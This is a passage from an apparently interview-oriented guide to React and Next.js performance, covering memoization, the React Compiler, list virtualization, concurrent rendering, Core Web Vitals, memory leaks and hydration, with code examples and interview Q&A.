4. **Then memoize** where the Profiler shows wasted renders on expensive components.
5. Or let the **React Compiler** memoize automatically.

## 13.3 Why everything re-renders by default

When a component renders, **all of its children re-render** recursively, regardless of props. React's default is "re-render is cheap; correctness first". Most re-renders are fast. They become a problem when (a) the subtree is huge, (b) a component does expensive computation in render, or (c) it happens at high frequency (typing, scrolling, animations).

## 13.4 `React.memo`

```jsx
// memo: skip re-rendering if every prop is Object.is-equal to last time (shallow compare).
const ProductRow = memo(function ProductRow({ product, onSelect }) {
  return (
    <tr onClick={() => onSelect(product.id)}>
      <td>{product.name}</td>
      <td>{formatINR(product.price)}</td>
    </tr>
  );
});
```

memo only helps if the props are **actually stable**. These break it:

```jsx
function ProductTable({ products }) {
  const [selected, setSelected] = useState(null);
  return products.map((p) => (
    <ProductRow
      key={p.id}
      product={p}
      onSelect={(id) => setSelected(id)}   // NEW function every render -> memo useless
      style={{ color: 'red' }}              // NEW object every render  -> memo useless
    />
  ));
}
```

## 13.5 `useCallback` and `useMemo`: what they really do

```jsx
// useCallback(fn, deps) returns the SAME function reference until deps change.
const onSelect = useCallback((id) => setSelected(id), []);   // setSelected is stable

// useMemo(() => value, deps) caches a computed VALUE until deps change.
const rowStyle = useMemo(() => ({ color: 'red' }), []);      // or just hoist it out of the component!
const visible = useMemo(
  () => products.filter((p) => p.name.toLowerCase().includes(q.toLowerCase())),
  [products, q]
);
```

**When they help:**

1. Passing a callback/object to a `memo`-wrapped child (keeps its props stable).
2. The value is a dependency of another hook (`useEffect`, another `useMemo`) and you don't want it to fire every render.
3. Genuinely expensive computation (sorting/filtering thousands of items, heavy formatting). Rule of thumb: measure with `console.time`; if it's under ~1 ms, don't bother.

**When they're useless or harmful:**

- `useCallback` on a handler passed to a plain DOM element (`<button onClick>`): DOM elements don't memoize.
- `useMemo` for `a + b`: the memo bookkeeping costs more than the work.
- Deps that change every render: you pay for memo *and* recompute.

**Important:** memo is a performance hint, not a semantic guarantee. React may throw away the cache (e.g. offscreen). Never rely on `useMemo` for correctness (like "this effect only runs once because the object is memoized").

## 13.6 Custom comparison and why to avoid it

```jsx
const Chart = memo(ChartImpl, (prev, next) => prev.data.version === next.data.version);
// Returning true means "props are equal, skip render". Easy to get wrong: if you forget a
// prop, the component shows stale UI. Prefer making props stable instead.
```

## 13.7 Fix the structure first: state colocation and splitting

```jsx
// BEFORE: typing re-renders <HugeTable> and <Charts> on every keystroke.
function Dashboard() {
  const [query, setQuery] = useState('');
  return (
    <>
      <input value={query} onChange={(e) => setQuery(e.target.value)} />
      <SearchResults query={query} />
      <HugeTable />
      <Charts />
    </>
  );
}

// AFTER: the state moves into the only component that needs it. HugeTable and Charts
// don't re-render at all. Zero memo used.
function Dashboard2() {
  return (
    <>
      <SearchSection />
      <HugeTable />
      <Charts />
    </>
  );
}
function SearchSection() {
  const [query, setQuery] = useState('');
  return <><input value={query} onChange={(e) => setQuery(e.target.value)} /><SearchResults query={query} /></>;
}
```

## 13.8 The React Compiler

The **React Compiler** (stable 1.0 since late 2025) is a build-time (Babel/SWC) plugin that **automatically memoizes** components and values, at a finer grain than you would by hand. It analyses your code assuming you follow the Rules of React (pure render, no mutation of props/state, hooks rules).

```jsx
// You write:
function ProductTable({ products, q }) {
  const visible = products.filter((p) => p.name.includes(q));
  return <Table rows={visible} onSelect={(id) => track(id)} />;
}
// The compiler outputs code that caches `visible` (until products/q change) and the arrow
// function, so <Table> receives stable props. No useMemo/useCallback written by you.
```

What to say in interviews:

- It removes most manual `useMemo`/`useCallback`/`memo`, but **only works on code that follows the rules**. Code that mutates during render is skipped (it "bails out" for that component).
- You still need to understand memoization to debug, to work in non-compiled codebases (most existing code), and because it can't fix structural problems (a 10,000-row list still needs virtualization).
- Enable incrementally; the ESLint plugin (`eslint-plugin-react-hooks` recommended rules) reports code it can't optimize.

## 13.9 Measuring: the React Profiler and friends

- **React DevTools → Profiler**: record an interaction; see which components rendered, how long, and **"why did this render?"** (enable *Record why each component rendered*).
- **"Highlight updates when components render"** in DevTools settings: flashing boxes show what's re-rendering as you type.
- **Chrome DevTools → Performance**: see long tasks (red triangles), scripting vs rendering vs painting, and the INP of interactions. Use **CPU throttling 4x–6x** to simulate an average Android phone.
- `<Profiler id="table" onRender={(id, phase, actualDuration) => ...}>`: measure in code (e.g. send slow renders to analytics).
- Libraries: `why-did-you-render` in dev.

## 13.10 A real optimization walkthrough

```
 Symptom: typing in the filter box of a 2,000-row orders table lags (INP ~400 ms on a mid phone).
 1. Profiler: each keystroke renders <OrdersPage> (holds `filter` state) -> all 2,000 <Row>s. 380 ms.
 2. Structural fix: the rows really do depend on the filter, so colocation alone won't help.
 3. Make the work cheaper:
      a. Virtualize: render only ~30 visible rows (Ch 14).            -> ~25 ms
      b. useDeferredValue(filter): keep the input instant, filter at lower priority (Ch 15).
      c. memo(Row) + stable onSelect via useCallback (or the Compiler): rows that stay
         visible and unchanged skip rendering.
 4. Re-measure: INP ~60 ms. Ship it, and add a performance budget check so it doesn't regress.
```

## 13.11 Interview follow-ups

**Q: When does `React.memo` not prevent a re-render?**
When any prop changes reference (inline objects/arrays/functions), when the component's own state changes, or when a context it consumes changes. memo only shallow-compares props.

**Q: `useMemo` vs `useCallback`?**
`useCallback(fn, deps)` is `useMemo(() => fn, deps)`: one caches a function, the other caches any computed value.

**Q: Should you wrap every function in `useCallback`?**
No. It adds overhead and complexity. Use it when the function is passed to a memoized child, is a dependency of an effect/memo, or the Profiler shows a problem. With the React Compiler, mostly not at all.

**Q: What does the React Compiler do and what can't it do?**
It automatically memoizes components and hook values at build time for code that follows the Rules of React. It can't fix algorithmic problems (huge lists, expensive work), bad state placement, network waterfalls, or code that breaks the rules.

**Q: How do you find why a component re-rendered?**
React DevTools Profiler with "record why each component rendered", or "highlight updates", or `why-did-you-render`. Then trace the cause: parent render, state, context, or an unstable prop.

---

# Chapter 14: Big Lists & Virtualization

## 14.1 The problem

Rendering 10,000 rows creates 10,000+ DOM nodes (often 100,000 with cells). Initial render takes seconds, memory balloons, and scrolling and every re-render are slow. The browser struggles beyond a few thousand complex nodes regardless of React.

## 14.2 Virtualization (windowing): render only what's visible

```
  total list: 10,000 rows x 40px = 400,000px tall
  +------------------------------+
  | spacer (top) height = 4000px |   <- rows 0..99 NOT rendered, just empty space
  +------------------------------+
  | row 100  |                   |
  | row 101  |  viewport (600px) |   <- ~15 visible rows + a few "overscan" rows above/below
  | ...      |                   |
  | row 115  |                   |
  +------------------------------+
  | spacer (bottom)              |   <- rows 116..9999 NOT rendered
  +------------------------------+
  On scroll: compute startIndex = floor(scrollTop / rowHeight), render that slice.
  DOM nodes stay ~25 rows forever.
```

### Build it yourself (interview version, fixed row height)

```jsx
function VirtualList({ items, rowHeight = 40, height = 600, overscan = 5, renderRow }) {
  const [scrollTop, setScrollTop] = useState(0);

  const total = items.length * rowHeight;   // full scrollable height
  const start = Math.max(0, Math.floor(scrollTop / rowHeight) - overscan);
  const end = Math.min(items.length, Math.ceil((scrollTop + height) / rowHeight) + overscan);
  const visible = items.slice(start, end);

  return (
    <div
      style={{ height, overflowY: 'auto', position: 'relative' }}
      onScroll={(e) => setScrollTop(e.currentTarget.scrollTop)}
      role="list"
    >
      {/* the inner element has the FULL height, so the scrollbar is correct */}
      <div style={{ height: total, position: 'relative' }}>
        {visible.map((item, i) => (
          <div
            key={item.id}
            role="listitem"
            // absolutely position each row at its real offset
            style={{ position: 'absolute', top: (start + i) * rowHeight, height: rowHeight, left: 0, right: 0 }}
          >
            {renderRow(item)}
          </div>
        ))}
      </div>
    </div>
  );
}
```

### In production: TanStack Virtual (or react-window)

```jsx
import { useVirtualizer } from '@tanstack/react-virtual';

function OrdersTable({ rows }) {
  const parentRef = useRef(null);
  const virtualizer = useVirtualizer({
    count: rows.length,
    getScrollElement: () => parentRef.current,
    estimateSize: () => 48,      // estimate; with measureElement it handles VARIABLE heights
    overscan: 8,
  });
  return (
    <div ref={parentRef} style={{ height: 600, overflow: 'auto' }}>
      <div style={{ height: virtualizer.getTotalSize(), position: 'relative' }}>
        {virtualizer.getVirtualItems().map((v) => (
          <div key={rows[v.index].id} data-index={v.index} ref={virtualizer.measureElement}
               style={{ position: 'absolute', top: 0, transform: `translateY(${v.start}px)`, width: '100%' }}>
            <OrderRow order={rows[v.index]} />
          </div>
        ))}
      </div>
    </div>
  );
}
```

**Trade-offs to mention:** Ctrl+F browser search can't find unrendered rows; accessibility needs `aria-rowcount`/`aria-rowindex` for tables; variable heights need measurement; scroll restoration is harder. CSS `content-visibility: auto` is a lighter alternative for long *pages* (the browser skips rendering offscreen sections but keeps them in the DOM).

## 14.3 Pagination vs infinite scroll vs "load more"

| | Pagination | Infinite scroll | Load more button |
|---|---|---|---|
| Good for | Tables, search results, admin | Feeds, social, discovery | Product listings |
| Footer reachable? | Yes | No (often a complaint) | Yes |
| Shareable position | Yes (`?page=3`) | Hard | Partly |
| Memory over time | Constant | Grows (needs virtualization) | Grows |
| a11y | Best | Hardest | Good |

## 14.4 Interview follow-ups

**Q: How would you render 100,000 rows?**
Don't render them all. Virtualize (constant DOM size), paginate on the server or use infinite loading with a cursor, keep row components light and memoized, and move heavy filtering/sorting to the server or a Web Worker.

**Q: What breaks with virtualization?**
In-page find, some screen reader behaviours, variable row heights (need measuring), anchor links, and printing. Mitigate with ARIA attributes, server search, and measuring.

---

# Chapter 15: Concurrent React

## 15.1 The problem concurrent rendering solves

Before React 18, rendering was **synchronous and uninterruptible**: once React started rendering a big update (filtering 5,000 items), the main thread was blocked until it finished. Keystrokes queued up behind it, so the input felt frozen.

**Concurrent rendering** lets React **prepare multiple versions of the UI**, **interrupt** a low-priority render to handle an urgent one (typing), and **throw away** stale work.

```
 Without transitions:  [type 'a'] [==== render 5000 rows (200ms, blocks) ====] [type 'b' finally handled]
 With a transition:    [type 'a'] [render rows..][yield][type 'b' handled instantly][restart render for 'ab'..]
```

## 15.2 Urgent vs non-urgent updates

- **Urgent**: typing, clicking, pressing. They need to feel instant (physical feedback).
- **Transition**: the result of the interaction (filtered list, new tab content, navigation). Users accept a short delay.

## 15.3 `useTransition`

```jsx
import { useState, useTransition } from 'react';

function TabbedPage() {
  const [tab, setTab] = useState('about');
  const [isPending, startTransition] = useTransition();

  function selectTab(next) {
    // Marks this update as non-urgent. If the 'posts' tab is slow to render,
    // React keeps showing the OLD tab (interactive!) and can abandon the render
    // if the user clicks another tab meanwhile.
    startTransition(() => setTab(next));
  }

  return (
    <>
      <TabButtons active={tab} onSelect={selectTab} />
      <div style={{ opacity: isPending ? 0.6 : 1 }}>   {/* subtle pending hint, no spinner flash */}
        {tab === 'about' && <About />}
        {tab === 'posts' && <SlowPosts />}
      </div>
    </>
  );
}
```

In React 19, `startTransition` accepts **async functions** ("Actions"): `isPending` stays true while the async work runs, which is how `useActionState` and form actions work.

Rules: the input's own value must **not** be updated in a transition (it must stay urgent); transitions are for state updates, not for wrapping `fetch` timing.

## 15.4 `useDeferredValue`

Use it when you **don't own the state setter** (the value comes from props), or you want to keep one value urgent and a copy of it lagging:

```jsx
function Search({ items }) {
  const [query, setQuery] = useState('');
  // deferredQuery "lags behind" query. React first re-renders with the OLD deferredQuery
  // (cheap, the input updates instantly), then renders again in the background with the new one.
  const deferredQuery = useDeferredValue(query);
  const isStale = query !== deferredQuery;

  return (
    <>
      <input value={query} onChange={(e) => setQuery(e.target.value)} />
      <div style={{ opacity: isStale ? 0.5 : 1 }}>
        {/* MUST be memoized, otherwise it re-renders with the urgent update anyway */}
        <SlowList query={deferredQuery} items={items} />
      </div>
    </>
  );
}
const SlowList = memo(function SlowList({ query, items }) {
  const filtered = items.filter((i) => i.name.toLowerCase().includes(query.toLowerCase()));
  return <ul>{filtered.map((i) => <li key={i.id}>{i.name}</li>)}</ul>;
});
```

**Debounce vs deferred value:** debounce waits a *fixed time* even on a fast machine and always delays; `useDeferredValue` adapts: on a fast device it's almost instant, on a slow one it lags only as much as needed, and work is interruptible. For **network requests** you still want debounce (to reduce API calls); for **expensive rendering**, defer.

## 15.5 Suspense in depth

`<Suspense fallback>` shows a fallback while children are "not ready" (lazy code, data via `use`/Suspense-enabled libraries).

```jsx
<Suspense fallback={<PageSkeleton />}>
  <Header />
  <Suspense fallback={<FeedSkeleton />}>     {/* nested boundaries = progressive reveal */}
    <Feed />
  </Suspense>
  <Suspense fallback={<SidebarSkeleton />}>
    <Recommendations />
  </Suspense>
</Suspense>
```

- **Boundary placement is a design decision**: too few → one spinner for the whole page; too many → "popcorn" UI jumping around. Group things that should appear together.
- Already-visible content is **not** replaced by a fallback if the update is in a transition: React keeps the old UI and waits. Without a transition, it would flash the skeleton. This is why router navigations are wrapped in transitions.
- In SSR, Suspense boundaries are **streaming boundaries** (Chapter 18).

## 15.6 `<Activity>` (React 19.2)

```jsx
import { Activity } from 'react';

// Keeps a hidden subtree's STATE (scroll position, form inputs) while it's hidden,
// unmounts its effects (stops subscriptions), and renders it at low priority.
<Activity mode={tab === 'inbox' ? 'visible' : 'hidden'}>
  <Inbox />
</Activity>
// Use cases: tabs that remember their state, pre-rendering a likely next screen.
// Before: either unmount (lose state) or CSS-hide (effects keep running, still costs renders).
```

## 15.7 Interview follow-ups

**Q: What is concurrent rendering?**
React can work on a render in small units, yield to the browser, pause, resume, or discard it, and keep the current UI on screen meanwhile. Updates have priorities (urgent vs transition). It's opt-in per update via transitions/deferred values/Suspense.

**Q: `useTransition` vs `useDeferredValue`?**
`useTransition` wraps the *state update* you control and gives `isPending`. `useDeferredValue` gives a lagging *copy of a value*, useful when you receive the value as a prop or want to keep the original urgent. Both mark work as interruptible, low-priority rendering.

**Q: Does `useTransition` make code run faster?**
No. The same work is done (sometimes more). It improves **responsiveness** by letting urgent updates interrupt it. If the work itself is too slow, you still need to virtualize, memoize or offload.

---

# Chapter 16: Web Performance & Core Web Vitals

## 16.1 Why it matters (with money)

Google uses Core Web Vitals in search ranking, and e-commerce studies consistently show conversion drops as load time rises. In India, most users are on mid/low-end Android phones with variable 4G. Your MacBook on office Wi-Fi is **not** your user.

## 16.2 Core Web Vitals

| Metric | Measures | Good | Common causes when bad |
|---|---|---|---|
| **LCP** (Largest Contentful Paint) | Loading: when the biggest image/text block renders | ≤ 2.5 s | Slow server (TTFB), render-blocking JS/CSS, hero image discovered late or unoptimized, client-side rendering |
| **INP** (Interaction to Next Paint), replaced FID in 2024 | Responsiveness: delay from a tap/click/key to the next frame, across the **whole visit** | ≤ 200 ms | Long tasks, heavy re-renders, big hydration, third-party scripts |
| **CLS** (Cumulative Layout Shift) | Visual stability: unexpected layout jumps | ≤ 0.1 | Images/ads/embeds without dimensions, late-loading fonts, injected banners |

Supporting metrics: **TTFB** (server response time), **FCP** (first content painted), **TBT** (total blocking time, a lab proxy for INP).

**Lab vs field data:** Lighthouse runs on one simulated device (lab). Real users vary wildly. Collect **field data (RUM)** with the `web-vitals` library and look at the **75th percentile** (that's what Google uses).

```js
import { onLCP, onINP, onCLS } from 'web-vitals';

function send(metric) {
  // sendBeacon survives page unload (fetch may be cancelled when the tab closes)
  navigator.sendBeacon('/api/vitals', JSON.stringify({
    name: metric.name, value: metric.value, rating: metric.rating, id: metric.id,
    page: location.pathname,           // no query string: avoid logging tokens/PII in URLs
    // attribution build: which element was the LCP, which interaction was slow
  }));
}
onLCP(send); onINP(send); onCLS(send);
```

## 16.3 Improving LCP

```
 LCP time = TTFB + resource load delay + resource load time + element render delay
```

- **TTFB**: CDN, SSR/SSG instead of CSR, cache HTML at the edge, faster APIs.
- **Load delay**: make the LCP image discoverable in the HTML (not set via JS); add `fetchpriority="high"`; preload it. **Never lazy-load the LCP image.**
- **Load time**: right-size images (responsive `srcset`), modern formats (AVIF/WebP), compression.
- **Render delay**: less render-blocking CSS/JS; avoid client-only rendering of above-the-fold content.

```html
<img src="/hero-800.avif"
     srcset="/hero-400.avif 400w, /hero-800.avif 800w, /hero-1600.avif 1600w"
     sizes="(max-width: 600px) 100vw, 50vw"   <!-- tell the browser the display size -->
     width="800" height="450"                   <!-- reserves space: no CLS -->
     fetchpriority="high"                       <!-- LCP image: download first -->
     alt="Diwali sale: up to 60% off electronics" />

<img src="/footer-badge.webp" loading="lazy" decoding="async" width="120" height="40" alt="" />
```

## 16.4 Improving INP

INP = **input delay** (main thread busy when the user tapped) + **processing time** (your handlers + React render) + **presentation delay** (layout/paint of the result).

- Break long tasks (`scheduler.yield()`, Chapter 1).
- Reduce work per interaction: colocate state, memo, virtualization (Chapters 13–14).
- `startTransition` for non-urgent results (Chapter 15).
- Give **immediate visual feedback** first (pressed state, spinner), then do the heavy part.
- Reduce hydration cost: less client JS, Server Components, lazy hydration of below-the-fold widgets.
- Audit **third-party scripts** (chat widgets, tag managers, A/B tools): they're often the biggest INP offenders. Load them `async`/after interaction, or via Partytown/web workers.

## 16.5 Improving CLS

- Always set `width`/`height` or `aspect-ratio` on images, videos, iframes, ad slots.
- Reserve space for content that loads later (skeletons of the **same size**).
- Fonts: `font-display: swap` plus a metric-matched fallback (`size-adjust`), or `next/font`, which does this automatically.
- Never insert banners above existing content (cookie bars should overlay, not push).
- Animate with `transform` (doesn't affect layout).

## 16.6 JavaScript bundle size

Every KB of JS costs **download + parse + compile + execute**, and on a slow phone the CPU cost dominates. 300 KB of gzipped JS can be 1–2 s of main-thread work on a budget Android.

### Code splitting

```jsx
import { lazy, Suspense } from 'react';

// Route-level splitting: the admin bundle is only downloaded by admins who visit it.
const AdminPage = lazy(() => import('./pages/AdminPage'));

// Component-level splitting: heavy widgets that are below the fold or behind a click.
const RichTextEditor = lazy(() => import('./RichTextEditor'));   // e.g. 200KB editor

function Compose() {
  const [open, setOpen] = useState(false);
  return (
    <>
      <button
        onClick={() => setOpen(true)}
        // Prefetch on hover/focus: by the time they click, the chunk is (likely) downloaded
        onMouseEnter={() => import('./RichTextEditor')}
        onFocus={() => import('./RichTextEditor')}
      >Write a post</button>
      {open && (
        <Suspense fallback={<EditorSkeleton />}>
          <RichTextEditor />
        </Suspense>
      )}
    </>
  );
}
```

### Finding what's big

- `vite-bundle-visualizer`, `rollup-plugin-visualizer`, `@next/bundle-analyzer`, `source-map-explorer`.
- Check the cost before installing: bundlephobia.com / pkg-size.
- Usual suspects: `moment` (use `date-fns`/`dayjs`/`Intl`), full `lodash`, icon libraries imported as a whole, chart libraries, polyfills you don't need, duplicate versions of the same package.

### Performance budgets

Set limits in CI (e.g. `size-limit`, Lighthouse CI): "main bundle ≤ 170 KB gzipped, LCP ≤ 2.5 s on Moto G Power emulation". A PR that breaks the budget fails. This is how teams stop regressions.

## 16.7 Network & caching

- **Compression**: Brotli > gzip for text assets.
- **HTTP caching**: fingerprinted assets (`app.3f9a1c.js`) → `Cache-Control: public, max-age=31536000, immutable`. HTML → `no-cache` (revalidate) so new deploys are picked up.
- **CDN** close to users (Mumbai/Chennai/Delhi PoPs).
- **Resource hints**: `<link rel="preconnect" href="https://api.example.com">` (DNS+TCP+TLS early), `dns-prefetch`, `preload` (needed now), `prefetch` (likely next navigation), `modulepreload`.
- **HTTP/2 & HTTP/3**: multiplexing makes many small files OK; don't over-bundle into one giant file.
- **Service worker caching** for repeat visits and offline (Chapter 30).

## 16.8 Fonts

- Self-host (avoid an extra connection to a third-party domain), subset (only Latin, or add Devanagari only if needed), use `woff2`, preload the 1–2 critical weights, `font-display: swap`.
- Variable fonts replace many weight files with one.

## 16.9 A performance debugging checklist (scenario answers)

```
 "The page loads slowly":
   1. Field data or Lighthouse? Which metric is bad: LCP, INP or CLS? Which page/device?
   2. LCP: check TTFB (server/CDN), what the LCP element is, waterfall in the Network panel
      (is the hero image discovered late?), render-blocking resources, JS size.
   3. Fix the biggest contributor first, re-measure, add a budget.
 "Clicking feels laggy":
   1. Performance panel with CPU 4x throttle, record the interaction.
   2. Long tasks? Who: React render (Profiler), our handler, a third-party script?
   3. Colocate / memo / virtualize / transition / yield / web worker.
```

## 16.10 Interview follow-ups

**Q: What are Core Web Vitals and their thresholds?**
LCP ≤ 2.5 s (loading), INP ≤ 200 ms (responsiveness; replaced FID in March 2024), CLS ≤ 0.1 (stability), at the 75th percentile of real users.

**Q: Why did INP replace FID?**
FID measured only the input *delay* of the *first* interaction. INP measures the full latency (delay + processing + presentation) of interactions throughout the visit, which is closer to how responsive a page feels.

**Q: Why not lazy-load all images?**
Lazy-loading the LCP/above-the-fold image delays it (the browser waits for layout to know it's visible), so LCP gets worse. Lazy-load below-the-fold only.

**Q: How do you reduce bundle size?**
Analyze it first; route- and component-level code splitting; tree-shakable imports; replace heavy libraries; remove duplicates; ship modern JS to modern browsers; move logic to the server (Server Components ship zero JS); and enforce budgets in CI.

**Q: preload vs prefetch?**
`preload`: high priority, needed for *this* page soon (hero image, critical font). `prefetch`: low priority, likely needed for a *future* navigation. Misusing preload competes with critical resources.

---

# Chapter 17: Memory Leaks & Long-Lived SPAs

## 17.1 The problem

SPAs can stay open for days (dashboards, trading screens like Zerodha Kite, support tools). A small leak per navigation becomes hundreds of MB, then the tab crashes ("Aw, Snap!") or gets slow. Leaks are invisible in a 5-minute demo.

## 17.2 The usual leak sources in React apps

| Source | Example | Fix |
|---|---|---|
| Timers | `setInterval` without `clearInterval` on unmount | Clean up in effect cleanup |
| Event listeners | `window.addEventListener('resize', fn)` never removed | Remove in cleanup with the **same function reference**, or use `AbortController` signal |
| Subscriptions | WebSocket/observable/store subscription never unsubscribed | Unsubscribe in cleanup |
| Global caches | A module-level `Map` that grows forever | Bound it (LRU), or use `WeakMap` keyed by objects |
| Closures holding big data | A long-lived callback referencing a huge array | Don't capture what you don't need; null out refs |
| Detached DOM nodes | A JS variable/ref holding removed DOM nodes | Release references; third-party libs need `.destroy()` |
| Third-party widgets | Charts/maps/editors initialised in effects without destroy | Call their `destroy()`/`dispose()` in cleanup |
| Unbounded lists | Infinite feed that keeps 50,000 posts in DOM + memory | Virtualize; cap the cache; TanStack Query `maxPages` |

```jsx
useEffect(() => {
  // One AbortController can remove MANY listeners at once: clean and leak-proof.
  const ac = new AbortController();
  window.addEventListener('resize', onResize, { signal: ac.signal });
  window.addEventListener('keydown', onKey, { signal: ac.signal });
  const chart = new Chart(canvasRef.current, config);   // third-party
  return () => {
    ac.abort();          // removes both listeners
    chart.destroy();     // frees the library's internal objects + listeners
  };
}, []);
```

"Can't perform a React state update on an unmounted component" was a warning in React ≤17. It was removed in 18 because it was often a false alarm; but the underlying issue (an un-cancelled subscription) *is* a leak when the subscription lives on.

## 17.3 Finding leaks

1. Chrome DevTools → **Memory** → take a heap snapshot.
2. Do the suspicious action N times (open/close a modal 10 times, navigate back and forth).
3. Force GC (trash icon), take another snapshot, **compare**. Look at objects whose count grew by N, and at "Detached" DOM trees.
4. The **retainers** panel shows *who* is keeping the object alive (often a listener or closure).
5. The Performance monitor shows JS heap size and DOM node count over time: a sawtooth that keeps rising = a leak.

## 17.4 Interview follow-ups

**Q: How do you find a memory leak in a React app?**
Reproduce with repeated actions, compare heap snapshots, look for growing object counts and detached DOM nodes, follow retainers to the culprit (usually a listener, timer, subscription or global cache), and fix the cleanup.

**Q: What is a `WeakMap` and why does it help?**
Its keys are held weakly: if nothing else references the key object, it (and its value) can be garbage-collected. Good for caching metadata about objects without preventing their cleanup.

---


# Part D: Next.js

# Chapter 18: Rendering Strategies & Hydration

## 18.1 The real-world problem

A pure client-side React app (Create React App / Vite SPA) sends an almost empty HTML file plus a big JS bundle. Until that JS downloads and runs, the user sees a blank page; search engines and social media link previews see nothing useful. For an e-commerce product page in India on a slow phone, that's a lost sale. Next.js exists largely to solve **where and when HTML is generated**.

## 18.2 The strategies

```
 CSR  (Client-Side Rendering)
   server: empty <div id="root"> + bundle.js
   browser: download JS -> run -> fetch data -> render  ==> slow first paint, bad SEO, simple hosting

 SSR  (Server-Side Rendering, per request)
   server: run React for THIS request with fresh data -> full HTML
   browser: shows HTML immediately -> downloads JS -> HYDRATES  ==> fast first paint, fresh data,
                                                                  server cost per request, TTFB depends on data

 SSG  (Static Site Generation, at build time)
   build: render pages once -> HTML files on a CDN
   browser: instant HTML from CDN -> hydrate  ==> fastest, cheapest; data can be stale; rebuild to update

 ISR  (Incremental Static Regeneration)
   like SSG, but a page is regenerated in the background after N seconds or on-demand
   (revalidatePath/revalidateTag)  ==> static speed + reasonably fresh data

 Streaming SSR
   server sends the HTML shell immediately, then streams slower sections (Suspense boundaries)
   as their data resolves, in the SAME response  ==> fast TTFB/FCP even with slow data

 PPR  (Partial Prerendering) / Cache Components
   one page = a STATIC shell (prerendered, served from CDN) + DYNAMIC holes (streamed per request)
   e.g. product info static, "price for your PIN code" + cart count dynamic
```

| Strategy | Data freshness | TTFB | SEO | Server cost | Use for |
|---|---|---|---|---|---|
| CSR | Live (client fetch) | Fast (empty) but slow content | Weak | Low | Dashboards behind login, internal tools |
| SSR | Per request | Slower | Great | High | Personalized pages, search results |
| SSG | Build time | Fastest | Great | Lowest | Docs, blogs, marketing |
| ISR | Seconds-minutes | Fastest | Great | Low | Product/catalog pages, news |
| Streaming | Per request | Fast shell | Great | Medium | Pages mixing fast + slow data |
| PPR | Mixed | Fastest shell | Great | Low-medium | E-commerce PDPs, mostly-static pages with personal bits |

**Real answer to "which one?":** a modern Next.js app mixes them per route, and even per component.

## 18.3 Hydration explained

SSR HTML is "dead": it looks right, but buttons don't work until JS loads. **Hydration** is React running the components in the browser, building the fiber tree, and **attaching event handlers to the existing DOM** instead of recreating it.

```
 Server: render -> HTML string  ---->  Browser shows HTML (visible, NOT interactive)
                                                |
                                       JS bundle downloads & executes
                                                |
                                       hydrateRoot(): React renders in memory, walks the
                                       existing DOM, checks it matches, attaches listeners
                                                |
                                       NOW interactive   (gap = "uncanny valley": looks ready, isn't)
```

### Hydration mismatch errors

If the client's first render produces different output than the server HTML, React reports a hydration error, and may throw away the server HTML and client-render that subtree (slower, possible flicker).

Common causes and fixes:

```jsx
// 1. Time/random values differ between server and client
<p>{new Date().toLocaleTimeString()}</p>          // server time != client time
<p>{Math.random()}</p>

// 2. Browser-only APIs during render
const width = typeof window !== 'undefined' ? window.innerWidth : 0;  // server 0, client 1440 -> mismatch
const saved = localStorage.getItem('theme');                          // crashes on the server

// 3. Locale/timezone formatting
new Intl.DateTimeFormat().format(date)            // server in UTC, user in IST (+5:30)

// 4. Invalid HTML nesting: the browser "fixes" it, so the DOM differs from React's tree
<p><div>...</div></p>                              // <div> can't be inside <p>
<a><a></a></a>, <table> without <tbody>

// 5. Browser extensions modifying the DOM (Grammarly, translators): not your bug,
//    mostly harmless warnings on <body>/<html>.
```

Fixes:

```jsx
// A. Render client-only values AFTER hydration (two-pass rendering)
function LocalTime({ iso }) {
  const [mounted, setMounted] = useState(false);
  useEffect(() => setMounted(true), []);       // runs only in the browser, after hydration
  // First render (server AND client) returns the same placeholder -> no mismatch
  return <time dateTime={iso}>{mounted ? new Date(iso).toLocaleString('en-IN') : '…'}</time>;
}

// B. Format with an explicit timezone/locale on BOTH sides
new Intl.DateTimeFormat('en-IN', { timeZone: 'Asia/Kolkata', dateStyle: 'medium' }).format(d);

// C. Skip SSR for a component that can't render on the server (e.g. a map library touching window)
import dynamic from 'next/dynamic';
const Map = dynamic(() => import('./Map'), { ssr: false, loading: () => <MapSkeleton /> });
// (ssr:false must be used inside a Client Component in the App Router)

// D. Intentional single-element differences (e.g. a timestamp): suppress the warning
<span suppressHydrationWarning>{new Date().getFullYear()}</span>   // one level deep only; use sparingly

// E. Theme flash (dark mode): read the preference in a tiny inline <script> in <head> that sets a
//    class on <html> BEFORE React loads (what next-themes does), plus suppressHydrationWarning on <html>.
```

### Hydration cost

Hydration re-runs your components on the client. A big page = a big hydration long task = bad INP right when the user tries to tap. Remedies: **ship less client JS** (Server Components don't hydrate at all), **selective hydration** (React 18+ hydrates Suspense boundaries independently and prioritizes the one the user interacts with), and lazy-load below-the-fold interactive widgets.

## 18.4 Interview follow-ups

**Q: SSR vs SSG vs ISR?**
SSR renders per request (fresh, slower, costlier). SSG renders at build (fastest, can be stale). ISR serves static pages and regenerates them after a time interval or on demand, combining static speed with acceptable freshness.

**Q: What is hydration and why can it fail?**
Attaching React's interactivity to server-rendered HTML by re-running components on the client and reconciling with the existing DOM. It fails when the client's first render differs from the server HTML: time/random values, browser-only APIs, locale differences, invalid nesting, or extensions.

**Q: What is streaming SSR?**
Sending HTML in chunks over one response: the shell immediately, then each Suspense boundary's HTML (with a small inline script to slot it in place) as its data resolves. Improves TTFB/FCP and lets slow data not block the whole page.

**Q: What is selective hydration?**
With Suspense boundaries, React hydrates sections independently, can start before all JS is loaded, and prioritizes hydrating the section the user is interacting with (it records the click and replays it after hydration).

---

# Chapter 19: App Router & React Server Components

## 19.1 The big idea of Server Components (RSC)

Until RSC, **every** component shipped its code to the browser, even ones that only formatted data and never became interactive. A markdown renderer (60 KB), a date library, a syntax highlighter all landed in the user's bundle.

**React Server Components run only on the server.** Their code never ships to the browser. They can be `async`, read databases directly, use secrets, and send down only the **rendered result** (the RSC payload). **Client Components** (`'use client'`) are the familiar interactive components: they render on the server for the initial HTML *and* hydrate in the browser.

```
 Server Component                            Client Component ('use client')
 - runs on server only (build or request)    - runs on server (SSR HTML) AND in the browser
 - can be async, await db/fetch directly     - can use useState, useEffect, onClick, browser APIs
 - can use secrets, server-only libraries    - code is in the JS bundle
 - ZERO JS sent for it                       - must receive SERIALIZABLE props from server parents
 - cannot use state/effects/event handlers
```

**In the App Router, components are Server Components by default.** You opt into client with `'use client'` at the top of a file.

## 19.2 File conventions (App Router)

```
 app/
 ├── layout.tsx            root layout: <html><body>, wraps every page, PERSISTS across navigation
 ├── page.tsx              "/"
 ├── loading.tsx           automatic <Suspense> fallback for this segment
 ├── error.tsx             error boundary for this segment ('use client' required)
